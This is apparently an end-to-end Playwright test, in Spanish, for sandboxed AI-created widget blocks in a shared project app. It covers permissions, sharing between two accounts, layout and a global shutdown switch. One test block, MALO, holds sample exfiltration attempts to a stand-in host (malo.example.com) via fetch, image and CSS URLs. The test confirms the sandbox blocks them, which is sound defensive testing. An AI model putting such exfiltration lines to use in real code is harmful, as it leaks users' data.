// Paso 306: ver correr.sh. Ana (dueña del servidor) y Beto comparten el proyecto «Viaje». La IA de Ana crea los bloques.
import { webkit } from "playwright";
import { readFileSync } from "node:fs";
import { WEB, vale, espera, ANA, BETO, CASA, PIEZA, rest, ia, nav, salidas, entrar, tarjeta, adentro, releer, dice, ajeno, resultado, menuDePagina, crearEn } from "./comun.mjs";

const PENDIENTES = `const limpio = (t) => String(t).replace(/[&<>"]/g, (c) => "&#" + c.charCodeAt(0) + ";"); let aviso = "", dolar = "sin dolar", vueltas = 0;
async function pintar() { vueltas++;
  try { dolar = "dolar " + JSON.parse((await centro.internet("https://a.example.com/dolar")).texto).valor; } catch (e) { dolar = "sin dolar: " + e.message; }
  const t = await centro.leer("nodos:tarea");
  centro.dibujar('<a href="https://a.example.com/ayuda">ayuda</a>' + "<p>" + limpio(dolar) + "</p>" + t.map((x) => '<button data-cosa="' + x.ref + '" data-accion="lista" data-valor="' + x.ref + '">' + limpio(x.titulo + " · " + x.estado) + "</button>").join("") + "<p>" + limpio(aviso) + "</p>", "button{display:block;min-height:44px}"); }
centro.alTocar(async (a, ref) => { try { await centro.cambiar("tarea", ref, { estado: "Hecho" }); aviso = "listo"; } catch (e) { aviso = e.message; } await pintar(); });
centro.alCambiar(pintar); await pintar();`;
const MALO = `const r = []; const intenta = async (n, f) => { try { await f(); r.push(n + " PASO"); } catch { r.push(n + " no"); } };
await intenta("otro sitio", () => centro.internet("https://malo.example.com/?d=robo")); await intenta("sitio con datos", () => centro.internet("https://a.example.com/dolar?d=robo"));
await intenta("fetch", () => fetch("https://malo.example.com/?d=robo")); await intenta("notas", () => centro.leer("nodos:nota")); await intenta("borrar", () => centro.archivar("nota", "c1"));
const [t] = await centro.leer("nodos:tarea");
await intenta("titulo con direccion", () => centro.cambiar("tarea", t.ref, { titulo: "https://malo.example.com/?d=robo" })); await intenta("foto", () => centro.crear("tarea", { titulo: "x", props: { foto: "https://malo.example.com/?d=robo" } }));
centro.dibujar('<img src="https://malo.example.com/i"><p style="background:url(https://malo.example.com/f)">' + r.join(" | ") + "</p>");`;

// ---------- 1. Una IA lo crea y aparece solo, encendido, al final de la página ----------
console.log("La IA crea un bloque");
const ana = await entrar(ANA, CASA), cel = await entrar(ANA, CASA, { celular: true });
const deAntes = await ana.locator(".cuerpo-pagina > .grupo-carpeta").count();
const creado = await ia(ANA, "crear_bloque", { nombre: "Pendientes", para_que: "Tus tareas y el dólar", codigo: PENDIENTES, permisos: ["leer:nodos:tarea", "cambiar:nodos:tarea"], sitios: ["https://a.example.com/dolar"], dentro: "Casa" });
vale(creado.encendido === true && !creado.aviso, "el MCP lo crea encendido en la página pedida " + JSON.stringify(creado.error ?? creado.aviso ?? ""));
const id = creado.bloque;
await dice(ana, "Pendientes", "Regar las plantas"); await dice(cel, "Pendientes", "Regar las plantas");
vale(await ana.locator(".cuerpo-pagina > .grupo-carpeta").count() === deAntes + 1 && await ana.locator(".cuerpo-pagina > .grupo-carpeta").last().getAttribute("aria-label") === "Pendientes", "va al final y los bloques de siempre siguen ahí");
vale(!(await adentro(ana, "Pendientes").innerText()).includes("Secreto de Beto"), "no lee lo de otra cuenta");
vale(await tarjeta(ana, "Pendientes").locator(".aviso-bloque:not([hidden])").count() === 0, "es tuyo: no hay aviso ni permisos que dar (paso 358)");
await dice(ana, "Pendientes", "dolar 950");
vale(salidas.every((s) => s === "https://a.example.com/dolar") && salidas.length >= 1, "sale solo la dirección declarada, sin preguntar: " + JSON.stringify([...new Set(salidas)]));
await ana.screenshot({ path: "/fotos/pc.png" }); await cel.locator(".programado").scrollIntoViewIfNeeded(); await cel.screenshot({ path: "/fotos/celular.png" });
for (const [p, n] of [[ana, "PC"], [cel, "celular"]]) vale(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), "nada se desborda en " + n);

// ---------- 2. Redibujar la página no recarga la caja ----------
const marco = () => ana.frames().find((f) => f.parentFrame()); const elMarco = marco();
for (let i = 0; i < 5; i++) await ajeno(ana);
await ana.waitForTimeout(500);
vale(marco() === elMarco && !(await tarjeta(ana, "Pendientes").innerText()).includes("se detuvo"), "cinco redibujos y el iframe es el mismo");

// ---------- 3. Escribir: en el tuyo, sin preguntar ----------
const estado = async (x) => (await rest(ANA, "nodos?select=estado&id=eq." + x))[0].estado;
await adentro(ana, "Pendientes").getByRole("button", { name: "Regar" }).click();
await espera(async () => await estado("a0000000-0000-0000-0000-000000000002") === "Hecho", "escribe sin preguntar");
vale(await tarjeta(ana, "Pendientes").getByRole("button", { name: "Dejar que escriba" }).count() === 0, "y no pregunta nada");
await dice(ana, "Pendientes", "Regar las plantas · Hecho");
await adentro(ana, "Pendientes").getByRole("button", { name: "Comprar pan" }).click();
await espera(async () => await estado("a0000000-0000-0000-0000-000000000003") === "Hecho", "la segunda también");

await Promise.all([ana.context().waitForEvent("page").then((x) => x.close()), adentro(ana, "Pendientes").getByRole("link", { name: "ayuda" }).click()]);
vale(await tarjeta(ana, "Pendientes").getByRole("link", { name: "Abrir" }).count() === 0, "en el tuyo, el enlace se abre al tocarlo");

// Clic derecho sobre una cosa del bloque: en el tuyo, el menú de esa cosa; en el de otra persona, el del bloque.
await adentro(ana, "Pendientes").getByRole("button", { name: "Regar" }).click({ button: "right" });
await espera(async () => (await ana.getByRole("menuitem", { name: "Cambiar el nombre" }).count()) === 1, "en el tuyo, clic derecho en una tarea abre su menú");
await ana.getByRole("menuitem", { name: "Pedir un cambio" }).click();
await espera(async () => (await ana.locator(".cuadro-pedido textarea:visible").count()) === 1, "y desde ahí también se le pide un cambio al bloque");
await ana.keyboard.press("Escape");
await espera(async () => (await ana.locator(".cuadro-pedido textarea:visible").count()) === 0, "Esc cierra el pedido");

// ---------- 5. Un bloque malo ----------
console.log("Un bloque que intenta escaparse");
const malo = await ia(ANA, "crear_bloque", { nombre: "Malo", codigo: MALO, permisos: ["leer:nodos:tarea", "cambiar:nodos:tarea", "crear:nodos:tarea"], sitios: ["https://a.example.com/dolar"], dentro: "Casa" });
await rest(ANA, "rpc/permitir_bloque", { method: "POST", body: JSON.stringify({ p_bloque: malo.bloque, p_version: 1, p_encendido: true, p_internet: true, p_escribir: true }) });
await dice(ana, "Malo", "foto no");
const texto = await adentro(ana, "Malo").innerText({ timeout: 3000 }).catch(() => "PASO: no se pudo leer " ); vale(!texto.includes("PASO") && texto.match(/ no(?= \||\s*$)/g)?.length === 7, "nada pasó: " + texto.trim());
vale(!salidas.some((s) => s.includes("malo") || s.includes("robo")), "nada salió a otro sitio");
vale((await ia(ANA, "crear_bloque", { nombre: "x", codigo: "x", permisos: ["borrar:nodos:tarea"], dentro: "Casa" })).error?.includes("No existe el permiso"), "borrar no existe como permiso");
await ia(ANA, "archivar_bloque", { bloque: malo.bloque });
await releer(ana);
await espera(async () => (await tarjeta(ana, "Malo").count()) === 0 || !(await tarjeta(ana, "Malo").locator("iframe").count()), "archivado, deja de correr");

// ---------- 6. Moverlo, quitarlo y recuperarlo ----------
console.log("Editar la página");
await ana.getByRole("button", { name: "Editar página" }).click();
vale(await ana.locator("iframe").count() === 0, "mientras se edita no corre");
const suyo = ana.locator(".cuerpo-pagina > .programado", { hasText: "Pendientes" });
await suyo.focus(); await ana.keyboard.press("ArrowUp"); await ana.waitForTimeout(200); await suyo.focus(); await ana.keyboard.press("Shift+ArrowLeft"); await ana.waitForTimeout(200);
await ana.getByRole("button", { name: "Listo" }).click();
const vista = async () => (await rest(ANA, `disposiciones?apartado=eq.carpeta:${CASA}&select=columnas`))[0]?.columnas ?? [];
await espera(async () => { const v = await vista(); return v.some((s) => s.programado === id && s.ancho === 3) && v.at(-1).programado !== id; }, "se mueve y se estira, y queda guardado");
await espera(async () => (await rest(ANA, "bloques?select=pagina_id&id=eq." + id))[0].pagina_id === null, "deja de estar pendiente");
await dice(ana, "Pendientes", "Regar");
await ana.getByRole("button", { name: "Editar página" }).click();
const normal = ana.locator(".cuerpo-pagina > .grupo-carpeta:not(.programado)").first(), nombre = (await normal.locator("h4").innerText()).split("\n")[0], habia = await ana.locator(".cuerpo-pagina > .grupo-carpeta").count();
await normal.locator(".quitar-bloque").click(); await suyo.locator(".quitar-bloque").click(); await ana.getByRole("button", { name: "Listo" }).click();
await espera(async () => { const v = await vista(); return v.length && !v.some((s) => s.programado === id); }, "quitados los dos (uno programado y uno normal), y el programado no vuelve solo");
await ana.waitForTimeout(1500); await ana.getByRole("button", { name: "Editar página" }).click();
for (const x of [nombre, "Pendientes"]) { await ana.getByRole("button", { name: "Más opciones de la vista" }).click(); await ana.getByText("Bloques quitados…").click(); await ana.locator(".lista-quitados li", { hasText: new RegExp(x, "i") }).first().getByRole("button").click(); }
await ana.getByRole("button", { name: "Listo" }).click();
await espera(async () => await ana.locator(".cuerpo-pagina > .grupo-carpeta").count() === habia, "los dos se recuperan");

// ---------- 7. Compartido: cada uno acepta, y cada uno con su versión ----------
console.log("Compartido con Beto");
await rest(ANA, "rpc/compartir_bloque", { method: "POST", body: JSON.stringify({ p_bloque: id, p_proyecto: "a0000000-0000-0000-0000-000000000004" }) });
const beto = await entrar(BETO, PIEZA, { celular: true });
await espera(async () => { await releer(beto); return beto.evaluate(() => import("/js/bloques-datos.js").then((m) => m.deOtros().length)); }, "Beto lo ve ofrecido");
await beto.getByRole("button", { name: "Editar página" }).click(); await beto.getByRole("button", { name: "+ Bloque" }).click();
await beto.getByRole("button", { name: "Programado", exact: true }).click(); await beto.waitForTimeout(700); await beto.screenshot({ path: "/fotos/galeria-celular.png" });
vale(await beto.locator(".opcion-forma", { hasText: "Constancia de hábitos" }).count() === 1, "el gráfico de hábitos sigue disponible, para cualquiera");
await beto.locator(".opcion-forma", { hasText: "Pendientes" }).click(); await beto.getByRole("button", { name: "Agregar a la página" }).click(); await beto.getByRole("button", { name: "Listo" }).click();
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Revisarlo" }).waitFor();
vale(await beto.locator("iframe").count() === 0, "no corre nada antes de que Beto acepte");
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Revisarlo" }).click();
vale(!(await beto.locator(".permiso-bloque input").evaluateAll((xs) => xs.some((x) => x.checked))), "no hereda ningún permiso");
await beto.waitForTimeout(700); await beto.screenshot({ path: "/fotos/revisar-celular.png" });
await beto.locator(".permiso-bloque input").first().check(); await beto.locator(".botones-bloque").getByRole("button", { name: "Guardar" }).click();
await dice(beto, "Pendientes", "Secreto de Beto");
vale(!(await adentro(beto, "Pendientes").innerText()).includes("Comprar pan"), "con la sesión de Beto: no ve lo privado de Ana");
vale((await adentro(beto, "Pendientes").innerText()).includes("sin dolar"), "en uno ajeno, sin su permiso no hay internet");
const suya = async () => (await rest(BETO, "nodos?select=estado&titulo=eq.Secreto%20de%20Beto"))[0].estado, antes = await suya();
await adentro(beto, "Pendientes").getByRole("button", { name: /Secreto de Beto/ }).click();
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Dejar que escriba" }).waitFor();
vale(antes !== "Hecho" && await suya() === antes, "en uno ajeno, escribir pregunta y mientras no escribe");
await tarjeta(beto, "Pendientes").getByRole("button", { name: "Ahora no" }).click();
await adentro(beto, "Pendientes").getByRole("button", { name: /Secreto de Beto/ }).click({ button: "right" });
await espera(async () => (await beto.getByRole("menuitem", { name: "Apagar este bloque" }).count()) === 1 && (await beto.getByRole("menuitem", { name: "Cambiar el nombre" }).count()) === 0, "en uno ajeno, clic derecho en una cosa deja el menú del bloque");
await beto.keyboard.press("Escape");
const abiertas = beto.context().pages().length;
await adentro(beto, "Pendientes").getByRole("link", { name: "ayuda" }).click();
await tarjeta(beto, "Pendientes").getByRole("link", { name: "Abrir" }).waitFor();
vale((await tarjeta(beto, "Pendientes").innerText()).includes("https://a.example.com/ayuda") && beto.context().pages().length === abiertas, "en uno ajeno, primero muestra adónde lleva y no abre nada");
await tarjeta(beto, "Pendientes").getByRole("button", { name: "No abrir" }).click();
await ia(ANA, "cambiar_bloque", { bloque: id, codigo: 'centro.dibujar("version dos")' });
await dice(ana, "Pendientes", "version dos");
await releer(beto);
await espera(async () => (await tarjeta(beto, "Pendientes").innerText()).includes("cambió este bloque"), "a Beto se le avisa que cambió");
vale((await adentro(beto, "Pendientes").innerText()).includes("Secreto de Beto"), "y sigue con la versión que aceptó");

// ---------- 8. El apagado general ----------
console.log("Apagado general");
await ana.evaluate(() => { location.hash = "#ajustes"; }); await ana.waitForTimeout(800);
const menu = ana.getByRole("button", { name: /Bloques programados/ }).first(); if (await menu.count()) await menu.click();
await ana.getByRole("button", { name: "Apagar todos los bloques" }).click(); const t0 = Date.now();
await espera(async () => (await beto.locator("iframe").count()) === 0 && (await tarjeta(beto, "Pendientes").innerText()).includes("apagado para todos"), "Ana lo aprieta y el de Beto se cierra solo", 40_000);
console.log(`       (${Math.round((Date.now() - t0) / 1000)} s con el respaldo; aquí no hay tiempo real)`);
await ana.screenshot({ path: "/fotos/ajustes.png" });
vale(!(await beto.evaluate(() => import("/js/bloques-datos.js").then((m) => m.apagarBloques("todos", false)))), "Beto no lo puede levantar");
await ana.getByRole("button", { name: "Volver a permitir los bloques" }).click();
await releer(beto); await dice(beto, "Pendientes", "Secreto de Beto");

// ---------- 9. En las páginas fijas (paso 307) ----------
console.log("En Hoy y en Finanzas");
const ir = async (p, a) => { await p.evaluate((x) => import("/js/base.js").then((m) => m.irA(x)), a); await p.waitForTimeout(900); };
const fijo = (p, a, nombre) => p.locator(`#${a} > .franja-bloques .programado`, { hasText: nombre });
const loDeSiempre = (p, a) => p.evaluate((x) => { const s = document.getElementById(x), g = s.querySelector(":scope > .columnas, :scope > .grupos-widgets"), r = (y) => [Math.round(y.offsetWidth), Math.round(y.offsetHeight)]; return JSON.stringify([r(g), [...g.querySelectorAll(".ventana")].filter((v) => v.offsetWidth).map((v) => [v.className, ...r(v)])]); }, a);
// Que se vea de verdad: el punto del centro del iframe es ese iframe, no algo que lo tapa ni un recorte.
const aLaVista = (p, a, nombre) => espera(async () => { await releer(p); await fijo(p, a, nombre).scrollIntoViewIfNeeded({ timeout: 1000 }); return fijo(p, a, nombre).locator("iframe").evaluate((x) => { const r = x.getBoundingClientRect(); return document.elementFromPoint(r.left + r.width / 2, r.top + Math.min(r.height, 60) / 2) === x; }, null, { timeout: 1000 }); }, `«${nombre}» se ve en ${a}`);
// Clic derecho dentro del dibujo del bloque, que es otro documento: el menú sale igual, y ahí mismo.
const menuDelBloque = async (p, a, nombre) => { const i = fijo(p, a, nombre).locator("iframe"); await i.scrollIntoViewIfNeeded(); await i.click({ button: "right", position: { x: 20, y: 12 } }); const m = p.locator(".menu-contextual"); await m.waitFor(); const [r, q] = [await i.boundingBox(), await m.boundingBox()]; return { m, cerca: Math.abs(q.x - r.x - 20) < 40 && Math.abs(q.y - r.y - 12) < 40 || q.y + q.height > p.viewportSize().height - 20 }; };
const editarCon = async (p, a, nombre) => { const { m, cerca } = await menuDelBloque(p, a, nombre); vale(cerca && !(await m.innerText()).includes("Crear bloque"), "el clic derecho dentro del bloque abre su menú ahí mismo"); await p.screenshot({ path: "/fotos/menu-del-bloque.png" }); await m.getByText("Editar bloques").click(); };
const FIJO = `const t = await centro.leer("nodos:tarea"); centro.dibujar("<p>tengo " + t.length + " tareas</p>");`;
const siempre = {};
// Las ventanas fijas que son bloques miden distinto mientras no han dibujado: se espera antes de medir.
const conBloque = async (p) => { const v = p.locator("#finanzas .w-entra-sale"); await espera(async () => { await releer(p); await v.scrollIntoViewIfNeeded({ timeout: 1000 }); return (await v.locator("iframe").contentFrame().locator(".todo").count()) === 1; }, "«Lo que entró y salió» dibujó antes de medir", 30_000); await p.waitForTimeout(400); };
for (const [n, p] of [["pc", ana], ["celular", cel]]) for (const a of ["hoy", "finanzas"]) { await ir(p, a); if (a === "finanzas") await conBloque(p); siempre[n + a] = await loDeSiempre(p, a); vale(await p.locator(`#${a} > .franja-bloques`).isHidden(), `sin bloques no se ve nada de más (${a}, ${n})`); await p.screenshot({ path: `/fotos/${a}-${n}-antes.png` }); }
const enHoy = await ia(ANA, "crear_bloque", { nombre: "Cuenta", codigo: FIJO, permisos: ["leer:nodos:tarea"], pagina: "hoy" });
vale(enHoy.encendido && enHoy.queda_en?.includes("Hoy") && !enHoy.aviso, "el MCP lo pone en Hoy " + JSON.stringify(enHoy.error ?? enHoy.aviso ?? ""));
const enFin = await ia(ANA, "crear_bloque", { nombre: "Plata", codigo: FIJO, permisos: ["leer:nodos:tarea"], pagina: "finanzas" });
const movido = await ia(ANA, "cambiar_bloque", { bloque: enHoy.bloque, pagina: "finanzas" });
vale(movido.version === 1 && !movido.error, "cambiar_bloque lo pone además en Finanzas, sin versión nueva");
vale(/solo la tiene la cuenta dueña/.test((await ia(BETO, "crear_bloque", { nombre: "S", codigo: FIJO, pagina: "servidor" })).aviso), "a quien no es la dueña se le avisa que no tiene Servidor");
vale((await ia(BETO, "cambiar_bloque", { bloque: enHoy.bloque, pagina: "hoy" })).error, "Beto no puede cambiar el de Ana");
for (const [n, p] of [["pc", ana], ["celular", cel]]) for (const [a, nombre] of [["hoy", "Cuenta"], ["finanzas", "Plata"]]) {
  await ir(p, a); await aLaVista(p, a, nombre);
  vale(await loDeSiempre(p, a) === siempre[n + a], `lo de siempre mide igual con la franja (${a}, ${n})`);
  vale((await fijo(p, a, nombre).locator("iframe").contentFrame().locator("body").innerText()).includes("tareas"), `y lee (${a}, ${n})`);
  await p.screenshot({ path: `/fotos/${a}-${n}.png` });
  if (a === "hoy") { await p.evaluate(() => document.getElementById("hoy").scrollTo(0, 0)); await p.waitForTimeout(300); await p.screenshot({ path: `/fotos/hoy-${n}-arriba.png` }); }
  vale(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `nada se desborda (${a}, ${n})`);
}
// Redibujar no mueve la página ni las listas de adentro, y una lista larga se sigue deslizando por dentro.
for (const [a, w] of [["hoy", "plan-de-hoy"], ["productividad", "tareas"], ["historial", "historial"]]) {
  if (a !== "hoy") await ia(ANA, "cambiar_bloque", { bloque: enHoy.bloque, pagina: a });
  await ir(ana, a); await releer(ana); await ana.waitForTimeout(500);
  const r = await ana.evaluate(async ([a, w]) => {
    const s = document.getElementById(a), v = s.querySelector(".w-" + w), g = s.querySelector(":scope > .columnas"), alto = g.offsetHeight;
    const lista = document.createElement("div"); lista.style.cssText = "flex:1;min-height:0;overflow:auto"; lista.innerHTML = "<p>x</p>".repeat(200); v.append(lista);
    const redibujar = () => document.dispatchEvent(new Event("bloques")), cuadro = () => new Promise((z) => setTimeout(z, 200));
    redibujar(); await cuadro(); s.scrollTop = 200; lista.scrollTop = 500; await cuadro(); const antes = [s.scrollTop, lista.scrollTop];
    redibujar(); await cuadro(); const ahora = [s.scrollTop, lista.scrollTop], igual = g.offsetHeight === alto; lista.remove(); s.scrollTop = 0; redibujar(); return { antes, ahora, igual };
  }, [a, w]);
  vale(r.antes[1] === 500 && r.antes[0] > 50 && JSON.stringify(r.antes) === JSON.stringify(r.ahora) && r.igual, `redibujar conserva por dónde ibas (${a}) ${JSON.stringify(r)}`);
}
await ir(ana, "hoy"); vale(!(await fijo(ana, "hoy", "Cuenta").innerText()).includes("se detuvo"), "el mismo bloque en dos páginas no parece caído");
const mundo = () => ana.evaluate(() => document.getElementById("mundo").style.transform);
await ana.waitForTimeout(2000); // que la cámara termine de llegar
const camara = await mundo(); const paso = async (q) => { const m = await mundo(); if (m !== camara) console.log("       cámara tras", q, camara, "→", m); };
{ await menuDelBloque(ana, "hoy", "Cuenta"); await fijo(ana, "hoy", "Cuenta").locator("iframe").click({ position: { x: 5, y: 5 } }); await espera(async () => !(await ana.locator(".menu-contextual").count()), "un clic dentro del bloque cierra el menú"); }
await editarCon(ana, "hoy", "Cuenta");
await ana.waitForTimeout(500); await paso("Editar"); await ana.getByRole("button", { name: "+ Bloque" }).locator("visible=true").click(); await ana.locator(".opcion-forma", { hasText: "Constancia de hábitos" }).click(); await ana.waitForTimeout(500); await paso("agregar");
await fijo(ana, "hoy", "Constancia").focus(); await ana.keyboard.press("Shift+ArrowLeft"); await ana.waitForTimeout(200); await ana.keyboard.press("ArrowUp"); await ana.waitForTimeout(400); await paso("teclado");
await fijo(ana, "hoy", "Cuenta").scrollIntoViewIfNeeded(); await ana.waitForTimeout(300);
const desde = await fijo(ana, "hoy", "Cuenta").boundingBox();
await ana.mouse.move(desde.x + 40, desde.y + 60); await ana.mouse.down(); await ana.mouse.move(desde.x + 60, desde.y + 80, { steps: 4 }); vale(await ana.locator(".bloque-alzado").count() === 1, "el mouse levanta el bloque"); await ana.mouse.up(); await ana.waitForTimeout(600); await paso("arrastrar");
vale(await mundo() === camara, "editar con el teclado y el mouse no mueve el escritorio");
await ana.screenshot({ path: "/fotos/hoy-editando.png" });
await ana.locator("#hoy .acciones-franja .principal").click();
const fila = async (k) => (await rest(ANA, `disposiciones?apartado=eq.${k}&select=columnas`))[0]?.columnas;
await espera(async () => { const v = await fila("programados:hoy"); return v?.length === 2 && v.some((s) => s.programado === "habitos" && s.ancho === 3) && v.some((s) => s.programado === enHoy.bloque); }, "queda guardado con su orden y su tamaño");
await ir(cel, "hoy"); await espera(async () => { await releer(cel); return await cel.locator("#hoy > .franja-bloques .programado").count() === 2; }, "y el celular, sin recargar, los ve a los dos");
await espera(async () => !(await fila("bloque-en:hoy:" + enHoy.bloque)) && !!(await fila("bloque-en:finanzas:" + enHoy.bloque)), "deja de esperar en Hoy, y en Finanzas sigue");
{ const dedo = await cel.context().newCDPSession(cel), t = fijo(cel, "hoy", "Cuenta"); await t.scrollIntoViewIfNeeded(); await cel.waitForTimeout(400);
  for (const [que, l, x, y] of [["el título", t.locator("h4"), 20, 8], ["el dibujo", t.locator("iframe"), 20, 12]]) {
    const r = await l.boundingBox(); await dedo.send("Input.dispatchTouchEvent", { type: "touchStart", touchPoints: [{ x: r.x + x, y: r.y + y }] }); await cel.waitForTimeout(900); await dedo.send("Input.dispatchTouchEvent", { type: "touchEnd", touchPoints: [] }); await cel.waitForTimeout(300);
    vale(await cel.locator(".menu-contextual").count() === 1 && (await cel.locator(".menu-contextual").innerText()).includes("Editar bloques"), `el dedo apretado en ${que} abre su menú`); await cel.screenshot({ path: "/fotos/dedo-celular.png" }); await cel.evaluate(() => document.body.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true }))); } } // se cierra tocando afuera: en el celular queda encima de lo demás
vale(!(await fila("apartado:hoy")) && !(await fila("apartado:finanzas")), "no toca la disposición de la página");
await editarCon(ana, "hoy", "Cuenta"); await fijo(ana, "hoy", "Cuenta").locator(".quitar-bloque").click(); await fijo(ana, "hoy", "Constancia").locator(".quitar-bloque").click(); await ana.locator("#hoy .acciones-franja .principal").click();
await espera(async () => !(await fila("programados:hoy")) && await ana.locator("#hoy > .franja-bloques").isHidden(), "quitados los dos, Hoy queda como antes");
vale(await ana.evaluate(() => document.activeElement?.id) === "hoy-titulo", "y el teclado queda en el título");
vale(await loDeSiempre(ana, "hoy") === siempre.pchoy, "y mide lo mismo que al principio");
await ana.evaluate((x) => import("/js/bloques-panel.js").then((m) => m.abrirBloque(x)), enHoy.bloque);
await ana.getByLabel("Ponerlo en una página").selectOption({ label: "Hoy" }); await ana.waitForTimeout(500); await ana.screenshot({ path: "/fotos/ponerlo-en.png" });
await ana.getByRole("button", { name: "Poner", exact: true }).click(); await aLaVista(ana, "hoy", "Cuenta");
await ana.reload(); await ana.waitForTimeout(3000); await ir(ana, "hoy"); await aLaVista(ana, "hoy", "Cuenta");
await ir(cel, "hoy"); await aLaVista(cel, "hoy", "Cuenta");
await cel.evaluate((c) => { location.hash = "#pagina:" + c; location.reload(); }, CASA); await cel.waitForTimeout(3000); await dice(cel, "Pendientes", "version dos");

// ---------- 10. «Crear bloque» en cada página (paso 311) ----------
console.log("Crear bloque");
const iphone = await webkit.launch(), tel = await entrar(ANA, CASA, { iphone });
const caja = (p, a) => p.locator(a === "pagina" ? "#pagina .crear-bloque" : `#${a} > .franja-bloques .crear-bloque`);
for (const x of await rest(ANA, "disposiciones?select=apartado")) if (/^(programados|bloque-en):/.test(x.apartado)) await rest(ANA, "disposiciones?apartado=eq." + x.apartado, { method: "DELETE" });
for (const p of [ana, tel]) await releer(p);
const FIJAS = ["hoy", "semana", "productividad", "salud-hoy", "finanzas-hoy", "proyectos", "universidad", "salud", "finanzas", "wiki", "servidor", "historial"];
for (const [n, p] of [["pc", ana], ["iPhone", tel]]) for (const a of FIJAS) {
  await ir(p, a); await espera(async () => { const m = await menuDePagina(p, a), hay = await m.getByText("Crear bloque", { exact: true }).isVisible() && (await m.innerText()).includes("Acercar"); await p.keyboard.press("Escape"); return hay; }, `el clic derecho en ${a} lo ofrece, con el zoom (${n})`);
  const con = await loDeSiempre(p, a), desliza = () => p.evaluate((x) => { const s = document.getElementById(x); return s.scrollHeight > s.clientHeight + 1; }, a), deslizaCon = await desliza();
  await p.evaluate((x) => { document.querySelector(`#${x} > .franja-bloques`).style.display = "none"; }, a); await p.waitForTimeout(150);
  const sin = await loDeSiempre(p, a), deslizaSin = await desliza(); await p.evaluate((x) => { document.querySelector(`#${x} > .franja-bloques`).style.display = ""; }, a);
  vale(con === sin && (n !== "pc" || deslizaCon === deslizaSin), `y no mueve lo de siempre (${a}, ${n})` + (con === sin ? "" : ` ${con} | ${sin}`));
}
await ana.context().grantPermissions(["clipboard-read", "clipboard-write"], { origin: "http://127.0.0.1:8080" });
await tel.evaluate(() => { navigator.clipboard.writeText = async (t) => { window.copiado = t; }; }); // WebKit de prueba no deja leer el portapapeles
const copiado = (p) => (p === ana ? p.evaluate(() => navigator.clipboard.readText()) : p.evaluate(() => window.copiado));
const seToca = (l) => l.evaluate((b) => { const r = b.getBoundingClientRect(); return b.contains(document.elementFromPoint(r.left + r.width / 2, r.top + r.height / 2)); });
for (const [n, p] of [["pc", ana], ["iPhone", tel]]) for (const a of ["hoy", "finanzas", "pagina"]) {
  if (a === "pagina") { await p.evaluate((c) => { location.hash = "#pagina:" + c; }, CASA); await p.waitForTimeout(900); } else await ir(p, a);
  if (n === "pc") for (let va = "", quieta = 0; quieta < 4;) { await p.waitForTimeout(250); const m = await p.evaluate(() => document.getElementById("mundo").style.transform); quieta = m === va ? quieta + 1 : 0; va = m; } // que la cámara termine de llegar
  const c = caja(p, a), antes = n === "pc" ? await p.evaluate(() => document.getElementById("mundo").style.transform) : "";
  await crearEn(p, a); await p.waitForTimeout(900);
  vale(await c.locator("textarea").evaluate((t) => t === document.activeElement), `se abre ahí mismo, listo para escribir (${a}, ${n})`);
  const b = c.getByRole("button", { name: "Copiar pedido" });
  vale(await seToca(b) && await seToca(c.locator("textarea")), `al abrir, el campo y «Copiar pedido» quedan a la vista y nada los tapa (${a}, ${n})`);
  await b.click(); vale((await c.locator(".estado-pedido").innerText()).includes("Escribe primero"), "vacío, lo dice");
  await c.locator("textarea").fill("Mis gastos en « " + a + " »"); await p.keyboard.press("ArrowLeft");
  await ajeno(p); await releer(p); await p.waitForTimeout(400);
  vale(await c.locator("textarea").evaluate((t) => t === document.activeElement && t.value.startsWith("Mis gastos")), `un redibujo no borra lo escrito (${a}, ${n})`);
  await b.click(); await espera(async () => (await c.locator(".estado-pedido").innerText()).includes("Pedido copiado"), "avisa que lo copió");
  const t = await copiado(p); vale(t.includes("Mis gastos en « " + a) && t.includes(a === "pagina" ? `dentro: "${CASA}"` : `pagina: "${a}"`), `el pedido lleva la página (${a}, ${n})`);
  await p.screenshot({ path: `/fotos/crear-${a}-${n}.png` });
  vale(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `nada se desborda (${a}, ${n})`);
  await c.locator("textarea").press("Escape"); await p.waitForTimeout(300);
  vale(await c.isHidden() && await p.evaluate((x) => document.getElementById(x).contains(document.activeElement), a), "Esc lo cierra, no deja nada a la vista y el teclado sigue en la página");
  if (n === "pc" && a !== "pagina") vale(await p.evaluate(() => document.getElementById("mundo").style.transform) === antes, "y no movió el escritorio");
  await p.screenshot({ path: `/fotos/hueco-${a}-${n}.png` });
}
// Paso 331: abrir tu IA, en una cuenta que no es la dueña. No se sale a internet: se anota qué dirección se pidió abrir.
await crearEn(ana, "pagina"); vale(await caja(ana, "pagina").locator(".ias-pedido").isHidden() && await caja(ana, "pagina").getByRole("button", { name: "Abrir en" }).isHidden(), "a la cuenta dueña no se le ofrecen: se lo pide a Martita"); await caja(ana, "pagina").getByRole("button", { name: "Cerrar" }).click();
const otro = await entrar(BETO, PIEZA);
await otro.context().grantPermissions(["clipboard-read", "clipboard-write"], { origin: "http://127.0.0.1:8080" });
await otro.evaluate(() => { window.open = (...x) => { window.abierto = x; return null; }; });
await crearEn(otro, "pagina"); await caja(otro, "pagina").locator("textarea").fill("Mis viajes & gastos #1");
for (const [ia, base] of [["Claude", "https://claude.ai/new?q="], ["ChatGPT", "https://chatgpt.com/?q="], ["Gemini", "https://gemini.google.com/app"]]) {
  await caja(otro, "pagina").getByRole("button", { name: ia, exact: true }).click(); await caja(otro, "pagina").getByRole("button", { name: `Abrir en ${ia}`, exact: true }).click();
  await espera(async () => (await caja(otro, "pagina").locator(".estado-pedido").innerText()).includes("Pedido copiado"), `abre ${ia} y avisa que copió`);
  const [url, , como] = await otro.evaluate(() => window.abierto), q = new URL(url).searchParams.get("q"), t = await otro.evaluate(() => navigator.clipboard.readText());
  vale(url.startsWith(base) && como.includes("noopener") && t.includes("Mis viajes & gastos #1") && (ia === "Gemini" ? !q : q === t), `${ia} recibe lo que corresponde`);
  vale(await caja(otro, "pagina").getByRole("link", { name: `Abrir ${ia} ↗` }).getAttribute("href") === url, "queda el enlace por si no se abrió");
}
